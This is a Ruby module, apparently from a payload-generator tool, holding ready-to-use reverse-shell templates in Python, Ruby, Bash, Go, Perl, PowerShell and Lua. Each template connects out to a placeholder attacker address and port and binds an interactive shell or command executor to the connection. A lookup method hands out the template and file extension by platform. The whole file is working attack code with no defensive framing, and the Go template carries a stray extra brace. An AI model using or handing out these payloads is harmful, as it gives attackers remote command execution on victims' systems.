# frozen_string_literal: true

module YoungShellTemplates
  PYTHON = <<~PY
import signal
import os
import socket
import subprocess
import threading
if hasattr(signal, "SIG_IGN"):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
HOST = "__IP__"
PORT = __PORT__

def _sock_to_stdin(sock, pipe_in):
    try:
        while True:
            data = sock.recv(4096)
            if not data:
                break
            pipe_in.write(data)
            pipe_in.flush()
    except OSError:
        pass
    finally:
        try:
            pipe_in.close()
        except OSError:
            pass

def _stdout_to_sock(pipe_out, sock):
    try:
        while True:
            line = pipe_out.readline()
            if not line:
                break
            sock.sendall(line)
    except OSError:
        pass

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    s.connect((HOST, PORT))

    if os.name == "nt":
        proc = subprocess.Popen(
            ["cmd.exe", "/Q"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            bufsize=1,
        )

        t_in = threading.Thread(target=_sock_to_stdin, args=(s, proc.stdin), daemon=True)
        t_out = threading.Thread(target=_stdout_to_sock, args=(proc.stdout, s), daemon=True)
        t_in.start()
        t_out.start()

        proc.wait()
    else:
        import pty

        fd = s.fileno()
        for target_fd in (0, 1, 2):
            os.dup2(fd, target_fd)
        pty.spawn("sh")
finally:
    try:
        s.close()
    except OSError:
        pass
PY

  RUBY = <<~RB
#!/usr/bin/env ruby
# frozen_string_literal: true

require 'socket'

socket = TCPSocket.new('__IP__', __PORT__)
socket.setsockopt(Socket::IPPROTO_TCP, Socket::TCP_NODELAY, 1)

if Gem.win_platform?
  require 'open3'
  Open3.popen2e('cmd.exe', '/Q', '/K') do |stdin, out, wait|
    stdin.sync = true
    t1 = Thread.new { while (c = socket.recv(4096)) && !c.empty?; stdin.write(c); end } rescue nil
    t2 = Thread.new { while (c = out.readpartial(4096)); socket.write(c); end } rescue nil
    [t1, t2].compact.each(&:join)
    wait.value
  end
else
  begin
    require 'pty'
    PTY.spawn('/bin/sh', '-i') do |master, slave, pid|
      slave.close
      t1 = Thread.new { while (c = socket.recv(4096)) && !c.empty?; master.write(c); end } rescue nil
      t2 = Thread.new { while (c = master.readpartial(4096)); socket.write(c); end } rescue nil
      [t1, t2].compact.each(&:join)
      Process.wait(pid)
    end
  rescue LoadError
    socket.sync = true
    $stdin.reopen(socket); $stdout.reopen(socket); $stderr.reopen(socket)
    $stdout.sync = $stderr.sync = true
    exec('/bin/sh', '-i')
  end
end
RB

  BASH = <<~SH 
exec 5<>/dev/tcp/__IP__/__PORT__ && /bin/bash -i <&5 >&5 2>&5
  SH

  GO = <<~GO
package main

import (
	"net"
	"os/exec"
	"runtime"
)
func main() {
	c, err := net.Dial("tcp", "__IP__:__PORT__")
	if err != nil {
		return
	}
	defer c.Close()

	shell := "/bin/sh"
	args := []string{"-i"}
	if runtime.GOOS == "windows" {
		shell = "cmd.exe"
		args = []string{"/Q", "/K"}
	}

	cmd := exec.Command(shell, args...)
	cmd.Stdin = c
	cmd.Stdout = c
	cmd.Stderr = c
	_ = cmd.Run()
}
}
GO

  PERL = <<~PL
#!/usr/bin/env perl
use strict;
use warnings;
use Socket;

my $host = "__IP__";
my $port = __PORT__;

socket(my $sock, PF_INET, SOCK_STREAM, getprotobyname("tcp")) or die "socket: $!";
my $addr = sockaddr_in($port, inet_aton($host)) or die "inet_aton\n";
connect($sock, $addr) or die "connect: $!";

my $old = select($sock);
$| = 1;
select($old);

if ($^O eq "MSWin32") {
    open(STDIN,  "<&", $sock) or die $!;
    open(STDOUT, ">&", $sock) or die $!;
    open(STDERR, ">&", $sock) or die $!;
    exec("cmd.exe", "/Q", "/K") or die "cmd.exe: $!";
}

open(STDIN,  "<&", $sock) or die $!;
open(STDOUT, ">&", $sock) or die $!;
open(STDERR, ">&", $sock) or die $!;
exec("/bin/sh", "-i") or die "sh: $!";
PL
  
  PWS = <<~PWS 
$client = New-Object System.Net.Sockets.TCPClient('__IP__', __PORT__);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $data = ([System.Text.Encoding]::ASCII).GetString($bytes, 0, $i);
    $sendback = (Invoke-Expression -Command $data 2>&1 | Out-String);
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
    $sendbyte = ([System.Text.Encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte, 0, $sendbyte.Length);
    $stream.Flush();
}
$client.Close();
PWS

  LUA = <<~LUA_
local host, port = "__IP__", __PORT__
local socket = require("socket")

local tcp = assert(socket.tcp())
assert(tcp:connect(host, port))

while true do
  local cmd, status = tcp:receive("*l")
  if status == "closed" or not cmd then
    break
  end

  if cmd ~= "" then
    local f = io.popen(cmd, "r")
    if f then
      local out = f:read("*a") or ""
      f:close()
      tcp:send(out)
    end
  end
end

tcp:close()
LUA_

  ITEMS = {
    python:     { ext: ".py",  content: PYTHON },
    ruby:       { ext: ".rb",  content: RUBY   },
    bash:       { ext: ".sh",  content: BASH   },
    perl:       { ext: ".pl",  content: PERL   },
    golang:     { ext: ".go",  content: GO     },
    lua:        { ext: ".lua", content: LUA    },
    powershell: { ext: ".ps1", content: PWS    } 
  }

  def self.fetch(platform)
    ITEMS.fetch(platform.to_sym)
  end
end 
